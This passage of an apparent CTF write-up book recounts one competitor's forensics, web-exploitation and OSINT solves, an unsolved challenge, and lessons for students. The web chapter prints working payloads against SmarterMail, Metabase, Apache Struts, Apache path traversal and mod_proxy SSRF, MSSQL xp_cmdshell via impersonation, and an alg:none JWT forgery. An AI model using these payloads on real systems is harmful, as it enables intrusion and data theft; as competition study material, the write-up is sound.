The package was registry hives — SYSTEM , SOFTWARE , NTUSER.DAT , UsrClass.dat — plus setupapi.dev.log : USB history territory. A reference to Q3_Executive_Compensation_Plan.docx was the thread to pull. ShellBags record folders a user opened in Explorer and persist after those folders are deleted, so I parsed the hives and grepped ShellBag entries. The token embedded in a remembered path was the flag. Deleting a file does not delete the diary entry that recorded you opening its folder.

AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778}


### PoC — Sticky Fingers


Inventory the package: registry hives (SYSTEM, SOFTWARE, NTUSER.DAT, UsrClass.dat) plus setupapi.dev.log. That is USB-history territory.

Pull the thread: a reference to Q3_Executive_Compensation_Plan.docx. Search the hives for it and related paths.

Parse the hives with a registry parser and grep the ShellBag entries. ShellBags record folders opened in Explorer and persist after those folders are deleted.

Extract the full ShellBag path. The token embedded in that remembered path is the flag.

Commands / payload / code:

# parse NTUSER.DAT / UsrClass.dat with a registry parser

grep -a -i "Q3_Executive_Compensation_Plan" *.dat

# then read the ShellBag path containing the token

Result / flag:

AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778}


## Chronos Anomaly


This one fought me. The MFT, $LogFile, and EVTX package yielded encoded PowerShell, but I got stuck on extraction in the morning and parked it. When I came back to it in the early afternoon, the chain closed: Security.evtx event 4688 showed an EncodedCommand pointing at an alternate data stream, syspulse.dat , hanging off diagtrack_cache.dat — base64, XORed with a FILETIME. The trick was which timestamp: the standard-information times were timestomped, so I used the $FILE_NAME time from record 153662, and the JSON payload decrypted cleanly. Funny part: by the time I finished it, I realized I'd basically already had it earlier and forgotten. Classic.

PoC shape: EVTX 4688 → EncodedCommand → ADS syspulse.dat → base64-decode → XOR with LastWriteTimeUtc FILETIME taken from $FILE_NAME, not the timestomped SI attribute → JSON payload → flag.

AJCCBC{mft_t1m3st0mp_4ds_hunt-faed7d39aa0e6c7222ce39fa48ef7f2f}

In forensics, when two records disagree, the disagreement is the clue. Timestomping only works if you read the attribute the attacker forgot.


### PoC — Chronos Anomaly


Start from the package: $MFT, $LogFile, and the EVTX logs. In Security.evtx, event 4688 shows an encoded PowerShell command. Decode the EncodedCommand first; it is the map for everything else.

The decoded command reads an alternate data stream, syspulse.dat, hanging off C:\ProgramData\Diagnostics\diagtrack_cache.dat, base64-decodes it, and XORs each byte with the 8-byte little-endian FILETIME of the file's LastWriteTimeUtc, repeating every 8 bytes.

Parse the $MFT (my solver, chronos_solve.py, applies the update-sequence fixup and walks the attributes) and pull the ADS content plus every timestamp candidate for that record: $STANDARD_INFORMATION times and $FILE_NAME times.

The trick is which timestamp: the standard-information times were timestomped. The $FILE_NAME time from record 153662 is the real one. XOR with that FILETIME and the JSON payload decrypts cleanly (strip the BOM).

Read the flag out of the decrypted JSON.

Commands / payload / code:

import base64, struct

d = base64.b64decode(ads_syspulse_dat)

k = struct.pack('<Q', file_name_time_record_153662)

out = bytes(c ^ k[i % 8] for i, c in enumerate(d))

print(out.decode('utf-8-sig'))   # JSON payload with the flag

Result / flag:

AJCCBC{mft_t1m3st0mp_4ds_hunt-faed7d39aa0e6c7222ce39fa48ef7f2f}

Lesson learned Deleting a file doesn't delete the diary. Forensics folders, USB sticks, timestamps — and when two records disagree, that disagreement is usually the whole clue. The attacker forgot one attribute. Find it.


# Chapter 8 — Web Exploitation


Web was the category I feared, and it became the one I'm proudest of: 9 of 10 by close. Seven of those I can still walk you through step by step, so those are the ones in this chapter. The pattern never changed. Every challenge leaked its stack somewhere cheap — a login page, a JSON endpoint, .action URLs, a Server: header. From the version, a CVE lookup. From the CVE, a chain. And almost never a clean shell: I exfiltrated through card descriptions, redirect headers, and database tunnels. Decoys were everywhere — stale credentials, fake flags, redacted endpoints — and the real loot was always one layer deeper, corroborated twice.


## Mail Server


Page source leaked SmarterMail build 9504, two releases below the fix. CVE-2026-23760 let me reset the system administrator's password anonymously; CVE-2026-24423 made the server fetch a “hub” setup response and run its SystemMount.CommandMount in bash, so I stood up a fake hub behind a tunnel and answered with a crafted mount command.

curl -X POST http://3.1.224.56:10020/api/v1/auth/force-reset-password \

-H 'Content-Type: application/json' \

-d '{"IsSysAdmin":"true","OldPassword":"whatever","Username":"admin",

"NewPassword":"NewPass123!","ConfirmPassword":"NewPass123!"}'

# {"success":true,"resultCode":200}

Two gotchas I earned the hard way: admin was the only valid sysadmin name, and the fake hub's ClusterID had to be a valid GUID or the endpoint threw before mounting — while the mount verification “failed” every time, after the command had already run. Flag part 1 sat in the administrator's system messages; part 2 waited in /app/flag.txt , reachable only through the RCE. Split flags mean the first bug is never the whole solve.

AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}


### PoC — Mail Server


Fingerprint from page source: SmarterMail build 9504, two releases below the fix.

CVE-2026-23760: anonymously force-reset the system administrator password. Username must be admin; other names fail.

Log in as admin and read flag part 1 in the administrator system messages.

CVE-2026-24423: stand up a fake hub behind a tunnel and answer the server's hub setup fetch with a crafted SystemMount.CommandMount that runs in bash. ClusterID must be a valid GUID or it throws before mounting; mount verification 'fails' after the command already ran.

Through that RCE, read /app/flag.txt for part 2 and combine both parts.

Commands / payload / code:

curl -X POST http://3.1.224.56:10020/api/v1/auth/force-reset-password \

-H 'Content-Type: application/json' \

-d '{"IsSysAdmin":"true","OldPassword":"whatever","Username":"admin","NewPassword":"NewPass123!","ConfirmPassword":"NewPass123!"}'

# {"success":true,"resultCode":200}

# then fake-hub CommandMount (valid GUID ClusterID) -> bash -> cat /app/flag.txt

Result / flag:

AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}


## Metabase


The brief said the login was “secure” but the public API “tells a different story.” The login page leaked the exact version: Metabase v0.58.12, vulnerable to CVE-2026-72898 — unauthenticated SQL injection in POST /api/session/reset_password . The request schema is an open map, so extra JSON keys flow through to the SQL layer, and a user-id shaped as {"raw": "<SQL>"} executes stacked SQL via HoneySQL.

POST /api/session/reset_password

{"token":"1_0000","password":"<unique each time>",

"user-id":{"raw":"1); INSERT INTO core_session

(id,user_id,key_hashed,created_at)

VALUES ('<sid>',1,'<sha512(my_key)>',CURRENT_TIMESTAMP); --"}}

GET /api/user/current

Cookie: metabase.SESSION=<my_key>

-> {"is_superuser": true, "email": "admin@nexus-bi.internal"}

The stacked INSERT commits even though the endpoint returns 400 — blind, but committed. The rate limiter is keyed on the password field, not the IP, so a unique password per request defeats it; forged sessions occasionally 401, so I retried. As admin I could run native queries, and flag part 1 sat in a CLASSIFIED_VAULT table in the app database.

Part 2 needed real code execution: CVE-2026-59827 , H2 unsafe deserialization. A serialized gadget sent as SELECT CAST(X'<hex>' AS OTHER) made the server run shell commands — blind, so I exfiltrated through the app itself, having the server write command output into a collection description via its internal API and reading it back. cat /app/flag.txt gave part 2. Other players had left decoy cards and fake flags on the shared instance; I verified against the seeded vault row and the image-build-time file before trusting either half.

AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}


### PoC — Metabase


Login page leaks Metabase v0.58.12. Brief says public API tells a different story.

CVE-2026-72898: unauthenticated SQL injection in POST /api/session/reset_password. Extra JSON keys flow to SQL; user-id as {"raw":"<SQL>"} executes stacked SQL via HoneySQL.

Plant a session: INSERT INTO core_session with my session id, user_id 1, sha512 of my key. Endpoint returns 400 but INSERT commits. Rate limiter keys on password field, so use a unique password each request; retry occasional 401s.

GET /api/user/current with planted cookie -> is_superuser true, admin@nexus-bi.internal. Native query the CLASSIFIED_VAULT table for flag part 1.

CVE-2026-59827 H2 unsafe deserialization: SELECT CAST(X'<hex>' AS OTHER) with serialized gadget runs shell commands blind. Exfiltrate by having server write output into a collection description via internal API, read it back. cat /app/flag.txt = part 2. Verify against seeded vault row / build-time file; decoy cards existed.

Commands / payload / code:

POST /api/session/reset_password

{"token":"1_0000","password":"<unique each time>",

"user-id":{"raw":"1); INSERT INTO core_session (id,user_id,key_hashed,created_at) VALUES ('<sid>',1,'<sha512(my_key)>',CURRENT_TIMESTAMP); --"}}

GET /api/user/current  Cookie: <planted session>

# -> {"is_superuser": true, "email": "admin@nexus-bi.internal"}

# H2: SELECT CAST(X'<serialized gadget hex>' AS OTHER)  -> blind RCE

Result / flag:

AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}


## Iron Monolith


A vanished rock band, a forgotten file server, a rumor that the album cover hides a message. The site was a Monsta FTP 1.8.8 web client — and anonymous login just worked. The anonymous home exposed backup_passwords.txt with about 49 staff passwords. I stuffed them against the known usernames, and elena_vance opened the “Studio Master Archive”: liner-notes PDF, security debrief, manifests.

The debrief pointed at a “steganographic Caesar cipher” and mathematical “evil numbers” — even parity bitcount — “across the track stem indices.” I extracted the PDF: 107 stems, each prefixed with a two-digit hex code, plus a SYS_CODE sequence. Hex-to-ASCII produced a 107-character string that looked like an encrypted flag, and I burned real time on Caesar shifts, Vigenère keys, Bacon's cipher, and parity-bit grouping. All garbage. The SYS_CODE was flavor. The actual trick was simpler and sneakier:

PoC: take the hex-decoded string, then keep only the characters at stem indices whose binary form has an even number of 1-bits — indices 0, 3, 5, 6, 9, 10, 12, 15, 17, 18, 20, … The flag falls out cleanly. The ASCII string was the decoy; the index parity was the selector.

I love this challenge because it punished my cleverness. The hint was literal the whole time — “evil numbers across the indices” described the exact mechanism — and I still tried to be smarter than the hint. Read the brief literally. It is rule one in my playbook now because Iron Monolith put it there.

AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}


### PoC — Iron Monolith


Monsta FTP 1.8.8 web client; anonymous login works.

Anonymous home exposes backup_passwords.txt (~49 staff passwords). Stuff against known usernames; elena_vance opens Studio Master Archive.

Read liner-notes PDF + security debrief: 'evil numbers' (even parity bitcount) 'across the track stem indices'.

Extract 107 stems, each prefixed two-digit hex, plus SYS_CODE (flavor). Hex-to-ASCII gives 107-char decoy string. Caesar/Vigenere/Bacon/parity grouping = garbage.

Keep only characters at stem indices whose binary form has even number of 1-bits: 0,3,5,6,9,10,12,15,17,18,20,... Flag falls out.

Commands / payload / code:

s=''.join(chr(int(h,16)) for h in stem_hex_codes)  # 107 chars

flag=''.join(c for i,c in enumerate(s) if bin(i).count('1')%2==0)

Result / flag:

AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}


## Naval Struts


“An old naval intelligence portal… a very different era of web security.” .action URLs and a JSESSIONID cookie gave it away: Apache Struts 2. Dead ends first, as always — an HTML comment leaked interim credentials that logged into a “PENDING APPROVAL” account with zero records, and the sealed-records API returned the same redacted base64 blob at every clearance level. Both were flavor.

The real bug was a classic: S2-016 / CVE-2013-2251 . Struts 2.0–2.3.15 evaluates redirect: parameters as OGNL. My proof was one request:

GET /index.action?redirect:${3*7} -> Location: /21

Math evaluated means injection confirmed. Static calls failed until I reset member access, ProcessBuilder constructors were blocked, and Runtime.exec tokenizes on whitespace — but none of that mattered, because the OGNL result becomes the Location header of the redirect. I made OGNL read files with FileReader and Scanner and return their contents as the redirect target:

redirect:${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).

(#f=new java.io.FileReader('/app/flag.txt')).

(#s=new java.util.Scanner(#f)).(#s.useDelimiter('\\A')).

(#s.hasNext()).(#s.next())}

uid=1001(tomcat) confirmed execution, and /app/flag.txt contained a debrief that literally names the vulnerability and the official flag. When your injection result lands in a header, the header is your shell output.

AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}


### PoC — Naval Struts


.action URLs + JSESSIONID = Apache Struts 2. Ignore decoys: HTML-comment interim credentials (PENDING APPROVAL, zero records) and sealed-records API redacted blob at every clearance.

S2-016 / CVE-2013-2251: Struts 2.0-2.3.15 evaluates redirect: parameters as OGNL. Prove it: redirect:${3*7} -> Location: /21.

Reset member access, use FileReader+Scanner to read files; OGNL result becomes Location header, so header is output. (ProcessBuilder blocked, Runtime.exec whitespace tokenizing - not needed.)

Read /app/flag.txt via redirect header; debrief inside names vuln and official flag. uid=1001(tomcat) confirmed execution.

Commands / payload / code:

GET /index.action?redirect:${3*7}   ->  Location: /21

redirect:${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#f=new java.io.FileReader('/app/flag.txt')).(#s=new java.util.Scanner(#f)).(#s.useDelimiter('\\A')).(#s.hasNext()).(#s.next())}

Result / flag:

AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}


## NovaCorp


A “strangely empty” corporate page whose only real content was hints: config at /opt/webapp/app.conf , a “Sync Agent Listener” on tcp/10101. That port spoke TDS — MSSQL — when I probed it. The chain I built had four hops.

Hop 1, web compromise. Apache was vulnerable to CVE-2021-41773 path normalization; /icons/ is an alias, so /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd read arbitrary files as www-data . Hop 2, credentials. /opt/webapp/.env held the live database login, novacorp_sync . The failover password was last quarter's, the legacy reporting credentials were expired, and the SSH key was labeled fake — three decoys in one directory.

Hop 3, the pivot. Inside MSSQL as a read-only sync user, sys.servers showed a linked server, INTERNAL_DB , with RPC enabled. EXEC (...) AT INTERNAL_DB landed me on the internal host as svc_warehouse_sync — still read-only, with a suspicious command-queue table pair I could not insert into. Hop 4, the identity trick. sys.server_permissions showed my sync user held IMPERSONATE on sql_maint_agent — the brief's “user identities interact” hint, made literal. EXECUTE AS LOGIN switched my context to the maintenance account, which held a database-scoped EXECUTE grant on xp_cmdshell , bypassing the disabled server-level setting.

EXEC ('EXECUTE AS LOGIN=''sql_maint_agent'';

use SecureCoreDB;

EXEC dbo.xp_cmdshell ''cat /app/flag.txt''') AT INTERNAL_DB

Every hop was a legitimate feature used as intended by the wrong person: file aliases, linked servers, impersonation grants, scoped permissions. Read-only is a starting point, not a wall.

AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}


### PoC — NovaCorp


Hints on empty page: config /opt/webapp/app.conf, Sync Agent Listener tcp/10101 speaking TDS/MSSQL.

Hop 1 CVE-2021-41773 Apache path normalization via /icons/ alias: /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd as www-data.

Hop 2 read /opt/webapp/.env: live DB login novacorp_sync. Ignore decoys: failover (last quarter), legacy reporting (expired), fake SSH key.

Hop 3 MSSQL linked server INTERNAL_DB, RPC enabled: EXEC (...) AT INTERNAL_DB lands as svc_warehouse_sync, read-only.

Hop 4 sys.server_permissions: IMPERSONATE on sql_maint_agent. EXECUTE AS LOGIN, then database-scoped EXECUTE on xp_cmdshell bypasses disabled server-level setting. cat /app/flag.txt.

Commands / payload / code:

EXEC ('EXECUTE AS LOGIN=''sql_maint_agent''; use SecureCoreDB; EXEC dbo.xp_cmdshell ''cat /app/flag.txt''') AT INTERNAL_DB

Result / flag:

AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}


## None Shall Pass


“None Shall Pass,” the gateway proudly said — 122 solves by the time I stared at it, which told me it was very doable and I was missing something ordinary. The public site was a static landing page, but /robots.txt disallowed /admin , /api/internal/ , and /gateway-status.json , and noted that internal microservices had moved to loopback ports 8080–8090. The status file named them: public portal on 8000, an internal operations microservice on 8080 behind JWT bearer auth, a legacy XML-RPC relay on 8085. The information needed to reach the hidden service was already exposed to the public, exactly as the brief teased. Error pages leaked Apache 2.4.48.

Apache 2.4.48 is vulnerable to CVE-2021-40438 , a mod_proxy SSRF: a request URI containing unix: , a very long socket path, then |http://… makes Apache fall back to fetching the URL after the pipe. The guard had permission to retrieve resources ordinary visitors cannot — so I asked the guard.

GET /?unix:AAAAAAAA...(5000+ As)...|http://127.0.0.1:8080/api/v1/discovery HTTP/1.1

Host: 3.1.224.56:10060

Discovery handed me the map: register, login, profile, and admin endpoints including /api/admin/flag . I registered a normal operator account through the same primitive, logged in, and got an honest HS256 JWT — which the flag endpoint rejected, correctly, because operators are not administrators. Then the second flaw the brief promised: the verifier was not as strict as it seemed. It accepted unsigned tokens.

base64url({"typ":"JWT","alg":"none"}) + "." +

base64url({"sub":"dale","role":"admin",

"iss":"zenith-internal-auth","iat":<now>,"exp":<future>}) + "."

GET /?unix:AAA...|http://127.0.0.1:8080/api/admin/flag

Authorization: Bearer <forged-none-alg-admin-jwt>

“Administrator Level 5,” the service replied, and handed over the flag. I had convinced the system I belonged at the very top, with a signature that was no signature at all. The steps were simple: read what the server volunteers, use the guard's own permissions, and test whether verification actually verifies.

AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}


### PoC — None Shall Pass


Read what server volunteers: /robots.txt disallows /admin, /api/internal/, /gateway-status.json; internal microservices on loopback 8080-8090. Status file: portal 8000, ops microservice 8080 behind JWT, XML-RPC relay 8085. Error pages leak Apache 2.4.48.

CVE-2021-40438 mod_proxy SSRF: URI with unix:, very long socket path, then |http://... makes Apache fetch URL after pipe - guard retrieves what visitors cannot.

SSRF to http://127.0.0.1:8080/api/v1/discovery for endpoint map incl. /api/admin/flag. Register/login operator through same primitive; honest HS256 JWT correctly rejected for admin.

Second flaw: verifier accepts unsigned alg:none tokens. Forge admin JWT, SSRF GET /api/admin/flag with it.

Commands / payload / code:

GET /?unix:AAAAAAAA...(5000+ As)...|http://127.0.0.1:8080/api/v1/discovery HTTP/1.1

Host: 3.1.224.56:10060

token = base64url({"typ":"JWT","alg":"none"})+'.'+base64url({"sub":"dale","role":"admin","iss":"zenith-internal-auth","iat":<now>,"exp":<future>})+'.'

GET /?unix:AAA...|http://127.0.0.1:8080/api/admin/flag

Authorization: Bearer <token>

Result / flag:

Administrator Level 5 -> AJCCBC{apache_mod_proxy_cve_2021_40438_jwt_none_alg_pwn3d_21XSl8GL1ddoBGkR}

Lesson learned Fingerprint first, read the brief literally, expect decoys, and don't wait for a clean shell. If the app will store your output somewhere, that's your exfiltration. Sideways counts.


# Chapter 9 — The Chemistry Teacher (OSINT)


Part 1 fell first and gave me a prefix to hold onto: the dog was Oliang , and the flag began AJCCBC{0s1nt_tr4ck3r_ . Part 2 was a photograph — a Reddit post asking whether an open parking lot across from a school allows short-term waiting at night, meeting someone near “this intersection” around 10 PM. No street named. Zero comments. The photo was the only clue: yellow-white checkerboard crosswalks, a school with banyans and a guard booth, a tall white finned utility building, a long beige balcony apartment behind a fenced grass parking strip, a blue two-panel directional sign, and a faded cursive shop sign I could not read at native resolution.

What followed was the longest grind of my day. Reverse-image search found nothing. Geolocation sites all just shrugged and said “Taipei, Taiwan” and nothing finer — every coordinate they gave me died the second I checked it on Street View. One site sat behind a human-check my browser could not pass nine times running. Nine. I counted. So I mined systematically: institutional buildings near schools and parking lots across Taipei and Taichung, telecom exchanges, libraries, welfare halls, substations, the original checkerboard-crosswalk pilot intersections. Roughly forty candidates died on Street View. I tested shop names against the portal as I went — Hai Dao ISLAND, Lutetia, The Lasagna Bar, due matti, Cafe Ballet, J12 Cafe, All Day Roasting Company — all rejected. One near-miss, a cursive “Illisa” at Chongqing North Road, was rejected in every casing.

By mid-afternoon my notes to myself were basically: Part 1 done, Part 2 ???, please send help. I kept a falsified-locations list so no effort was spent re-checking dead corners. That list, boring as it sounds, is what made the ending possible.

The answer was sitting in the un-mined list: Wuchang Elementary School in Zhongshan District. Checkerboard crosswalks and banyans at the school corner, the white six-storey finned building, the old barred-balcony apartment, the fenced parking lot, the blue P / Wuchang St Car Park sign, the cross street at the east end — every element of the photo, in order. I zoomed the shop behind the blue sign in Street View and read it at last: BOSCH , a Bosch kitchen-appliance store. The cursive sign that had haunted me was never the answer; the shop behind the sign was.

Location: Wuchang Street & Lane 39, Section 3, Minquan East Road, Zhongshan District, Taipei.

Coordinates: 25.0642907, 121.5425583.

Portal check: Bosch rejected; BOSCH accepted. Exact uppercase mattered.

When it finally landed, with about 52 minutes left, my first reaction was just laughing at my screen. How did I find it? No genius moment. Just brute force, checking corners in parallel, and that boring falsified list — crossing places off until one corner of Taipei matched every single element in order. Geolocation, I learned that afternoon, is not a flash of recognition. It is forty documented failures and one survivor.

AJCCBC{0s1nt_tr4ck3r_ch3m1st_l0c4t3d_72BqhhrIYFEtxSTl}

I kept the photos from this hunt, by the way — Oliang, the corner, the unreadable signs. They're at the back of the book (Appendix C). I earned those pictures.

Lesson learned Geolocation isn't a flash of genius, it's elimination with notes. Forty wrong corners, written down, are worth more than one lucky guess. Also: exact casing matters. BOSCH, not Bosch. I will never forget that.


## The Chemistry Teacher



### PoC — The Chemistry Teacher


Part 1: dog is Oliang; flag prefix AJCCBC{0s1nt_tr4ck3r_ .

Part 2 photo clues: yellow-white checkerboard crosswalks, school+banyans+guard booth, tall white finned utility building, long beige balcony apartment behind fenced grass parking strip, blue two-panel sign, faded cursive shop sign unreadable at native resolution. Reddit post: parking lot across from school, intersection, ~10 PM, no street named, zero comments.

Reverse-image/geolocation sites only said Taipei/Taichung; every coordinate died on Street View. Systematically mine institutional buildings near schools/parking, telecom exchanges, libraries, welfare halls, substations, checkerboard-crosswalk pilots. Keep falsified list (~40 corners). Test shop names in portal as you go - all rejected incl. Illisa in every casing.

Survivor: Wuchang Elementary School, Zhongshan District. Match every element in order, zoom shop behind blue sign in Street View: BOSCH kitchen-appliance store.

Submit exact uppercase BOSCH (Bosch rejected). Location Wuchang St & Lane 39, Sec. 3, Minquan E. Rd, Zhongshan, Taipei; 25.0642907, 121.5425583. Solved ~52 min left.

Commands / payload / code:

# elimination, not recognition: falsified-corners list -> Street View element-by-element match

# portal answer: BOSCH   (exact uppercase; 'Bosch' rejected)

# 25.0642907, 121.5425583

Result / flag:

AJCCBC{0s1nt_tr4ck3r_ch3m1st_l0c4t3d_72BqhhrIYFEtxSTl}


# Chapter 10 — Danny's Secret


Danny Calloway, trusted closing agent in Tampa, escrow money disappearing, vanished before investigators could question him — and his staff portal left behind: forgotten backups, overlooked directories, a poorly secured login. Nineteen people solved it. I was not one of them. This chapter is me picking apart why, because a writeup that only shows the wins is just marketing.

Recon was generous. The site leaked a debug console at /internal/tpl-preview and said the old X-Debug-Token was in /backup/ . The backup index exposed downloadable files; deploy_notes.txt gave me the token, gam-dbg-7f3a9c2e-legacy-oct2026 . POSTing template source to the preview evaluated it — {{7*7}} returned 49 — and other solvers' probes in the post comments confirmed I was on the intended surface. I thought I was close.

I was not. The preview only rendered plain numeric expressions; {{config}} , {{flag}} , object-graph payloads — everything interesting returned “cache miss.” It was a restricted evaluator, a decoy wearing an SSTI costume. Backup downloads were whitelist-only, no traversal, and the SQLite snapshot was not exposed. The flag in the deploy notes was a decoy too. Then the shared instance buckled under load: real routes hung while static files and fast 404s still answered, then the upstream went to 502s, then it restarted. I lost time I could not afford, and so did everyone — but nineteen solvers still got through, so I will not blame the server for my result.

In the final stretch I ran persona passwords, SQL injection probes, cookie and header bypasses, directory brute-forcing, and finally 120 username-and-password combinations against the login. Nothing. With about ten minutes left I made the correct call: stop, submit what I had, screenshot the scoreboard at 5:00, and be ready to message the staff if I finished top five. Danny kept his secret. There was another way in — nineteen solves prove it — and finding it after the fact, from a proper writeup, is homework I still owe myself.

Lesson learned The one that got away taught me the most, annoyingly. A decoy that looks like the intended path will happily eat your last hour. When the clock starts making decisions for you, cut losses early and protect what you already have.


## Danny's Secret (unsolved)



### PoC — Danny's Secret (unsolved)


Recon: debug console /internal/tpl-preview, old X-Debug-Token in /backup/. deploy_notes.txt token gam-dbg-7f3a9c2e-legacy-oct2026. POST template {{7*7}} -> 49, confirmed intended surface.

Dead end: preview only plain numeric expressions; {{config}}, {{flag}}, object-graph payloads -> 'cache miss'. Restricted evaluator decoy, not SSTI. Backup whitelist-only, no traversal, SQLite snapshot not exposed, deploy-notes flag decoy.

Instance buckled: real routes hung, static/fast 404 answered, 502s, restart. Time lost.

Final stretch: persona passwords, SQLi probes, cookie/header bypasses, directory brute-force, 120 username/password combos. Nothing.

With ~10 min left: stop, protect submissions, screenshot scoreboard. 19 solvers got through - another way exists; finding it from a proper writeup is homework owed.

Commands / payload / code:

POST /internal/tpl-preview  {{7*7}} -> 49

{{config}} / {{flag}} -> cache miss  (restricted evaluator)

# 120 login combos -> no access

Result / flag:

No flag. Unsolved at close - honest result, not fabricated.


# Loose Ends


Three loose ends deserve daylight instead of a tidy story.

FindMeMore and Heap Express. The portal ended at 9 of 10 with only Danny's Secret open, so these two fell sometime in my afternoon — I just can't retrace them anymore. At midday I was poking at FindMeMore's download.php and hitting a filter, and Heap Express had only just shown up. Somewhere between then and 5 PM they got solved and my notes didn't keep up. They count on the scoreboard; they don't get chapters. Sorry, future me.

Broken_Header. From the December 13 set, this one sat at zero solves platform-wide. I checked the attached meme-cat JPEG exhaustively — segments, EXIF and ICC slack, embedded signatures, XOR and base64, every bit plane, SOF dimension patching, LSB variants, JSteg/F5 extraction, steghide with thousands of context passwords, outguess. Nothing. My guess then and now: the upload itself was probably broken. Sometimes the challenge is just busted, and proving that carefully is also a result, even if it doesn't feel like one.

Submissions. Chimera Gate's flag I recovered but may never have submitted, same story with one December 13 flag, Data Breach. A flag in your terminal and a flag on the board are two different things. I learned that the dumb way.


## FindMeMore (solved, steps not preserved)



### PoC — FindMeMore (solved, steps not preserved)


Honest status: portal ended 9/10 web with only Danny's Secret open, so this fell in afternoon, but notes did not keep up. Midday I was poking download.php and hitting a filter.

No preserved PoC or flag in archive. Not inventing steps here.

Result / flag:

Flag not preserved in my notes; counted on scoreboard.


## Heap Express (solved, steps not preserved)



### PoC — Heap Express (solved, steps not preserved)


Honest status: had only just shown up at midday check; solved sometime before 5 PM, notes did not keep up.

No preserved PoC or flag in archive. Not inventing steps here.

Result / flag:

Flag not preserved in my notes; counted on scoreboard.


## Broken_Header (unsolved, Dec 13)



### PoC — Broken_Header (unsolved, Dec 13)


Zero solves platform-wide. Exhaustively checked meme-cat JPEG: segments, EXIF/ICC slack, embedded signatures, XOR/base64, every bit plane, SOF dimension patching, LSB variants, JSteg/F5, steghide with thousands of context passwords, outguess.

Nothing. Best guess: upload itself broken. Proving that carefully is also a result.

Commands / payload / code:

# segments/EXIF/ICC, bit planes, LSB, JSteg/F5, steghide (1000s passwords), outguess -> nothing

Result / flag:

No flag. Unsolved.


# Chapter 11 — Experience


The competition started at 10:00 AM my time and I was nervous in a way I did not expect. I teach this stuff. I build apps. I have done CTFs before. But this one was individual, seven hours, and the scoreboard had players from across ASEAN on it. There was nobody to pass a challenge to when I got stuck. That part hit me early.

The morning went better than I expected. Cryptography fell first, all three by about 10:11 AM, and that calmed me down a lot. By around 11:18 AM I was at 17 of 24 challenges and the top of the scoreboard was at 4,500. Reverse engineering, networking and mobile were done. I remember thinking, okay, maybe I actually belong here. Then web exploitation reminded me where I was weak. I said it myself that day, I am not good at web yet, and the afternoon was mostly me proving that and then slowly fixing it.

Pacing was the hardest part to manage, not any single challenge. Every challenge I stayed on too long was time taken from three easier ones. Parking a problem felt like giving up, even when it was the right call. Chronos Anomaly only fell after I walked away from it. The Chemistry Teacher hunt was the opposite problem: I could not walk away, because part 1 was done and part 2 was one photograph of a street corner in Taipei. I checked about forty wrong corners. My eyes were tired, I was re-checking places I had already crossed off, and when BOSCH finally matched with about 52 minutes left, I mostly just laughed. Relief, not pride. That is the honest version.

What went well: I kept moving, I wrote things down, and I did not use hints. That last one was my own rule and I kept it even when it cost me time. What went badly: I trusted decoys more than once, I spent too long trying to be clever on Iron Monolith when the hint was literal, and Danny's Secret ate my final stretch. Nineteen people solved Danny's Secret. I ran out of time on it, and with about ten minutes left I stopped, made sure my submissions were in, and took screenshots of the scoreboard at 5:00 PM. My profile showed 5,200 points and around 20th place. Not top five. No voucher. I was disappointed for maybe ten minutes, then mostly I was just tired and hungry.

If I am honest about the whole experience: the pressure was real, but it was a good kind of pressure. It showed me exactly where I am strong, where I am not, and how I behave when the clock is against me. I would do it again. I would just pace the last two hours better.


# Chapter 12 — Lessons Learned


I teach IT students in Marinduque, and I build with Pixel6. StarQuest gave me a syllabus disguised as a scoreboard. These are the patterns that kept working, the ones I now hand to anyone who asks how the day went.

Read the brief literally. “Evil numbers,” “the public API tells a different story,” “user identities interact,” a config path printed on a homepage — the hints described the exact mechanisms. My most expensive hours came from trying to be smarter than the hint.

Fingerprint first. Every web challenge leaked its stack somewhere cheap. Version, then CVE, then chain. Recon is not the prelude to the exploit; recon is the exploit's first half.

Expect decoys, corroborate twice. Stale credentials, fake flags, redacted endpoints, a flag-shaped string that was not the flag. Real loot matched a second source: a seeded database row and an image-build file, a debrief and a flag file.

Exfiltrate sideways. Collection descriptions, redirect headers, linked-server tunnels. None of my web exploits needed a clean shell, and blind execution is still execution if the app can store your output.

Networking. A DNS handshake token, a hardcoded app secret, a keylog in the handout. If the receiver can decrypt, so can you — find where the key had to travel.

Park blocked challenges. Breadth won my day. Chronos Anomaly and the Chemistry Teacher both fell after I walked away and came back; Danny's Secret is what happens when the clock, not the puzzle, makes the final decision.

And the reflection underneath the techniques: I came in admitting web exploitation was not my strength, and I left with 9 of 10 and a book's worth of proof-of-concept chains. Not because I became a different player in seven hours, but because the method — literal reading, cheap fingerprinting, decoy discipline, side-channel thinking — transfers across categories. That is the thing I most want my students to believe about themselves: you do not need to already be the person who solves it. You need a process that survives contact with a challenge you have never seen.

Lesson learned If I had to compress the whole day into one sentence for my students: you don't need to already be the person who can solve it — you need a process that still works when you've never seen the challenge before. Mine survived seven hours. Yours can too.

